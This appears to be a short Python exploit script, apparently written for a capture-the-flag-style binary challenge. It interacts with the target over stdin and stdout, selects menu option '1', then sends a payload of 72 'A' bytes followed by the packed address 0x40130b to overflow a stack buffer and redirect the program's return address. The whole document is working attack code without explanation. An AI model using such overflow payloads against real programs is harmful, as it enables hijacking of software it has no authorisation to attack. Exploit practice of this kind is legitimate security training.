import sys,struct,time
sys.stdin.buffer.read(0)
import select,os
def rd(t=1.5):
    o=b''
    while select.select([0],[],[],t)[0]:
        d=os.read(0,4096)
        if not d:break
        o+=d
    return o
b=rd(); sys.stderr.write(repr(b)+"\n")
sys.stdout.buffer.write(b"1\n");sys.stdout.buffer.flush()
b=rd(); sys.stderr.write(repr(b)+"\n")
sys.stdout.buffer.write(b"A"*72+struct.pack("<Q",0x40130b)+b"\n");sys.stdout.buffer.flush()
b=rd(3); sys.stderr.write(repr(b)+"\n")
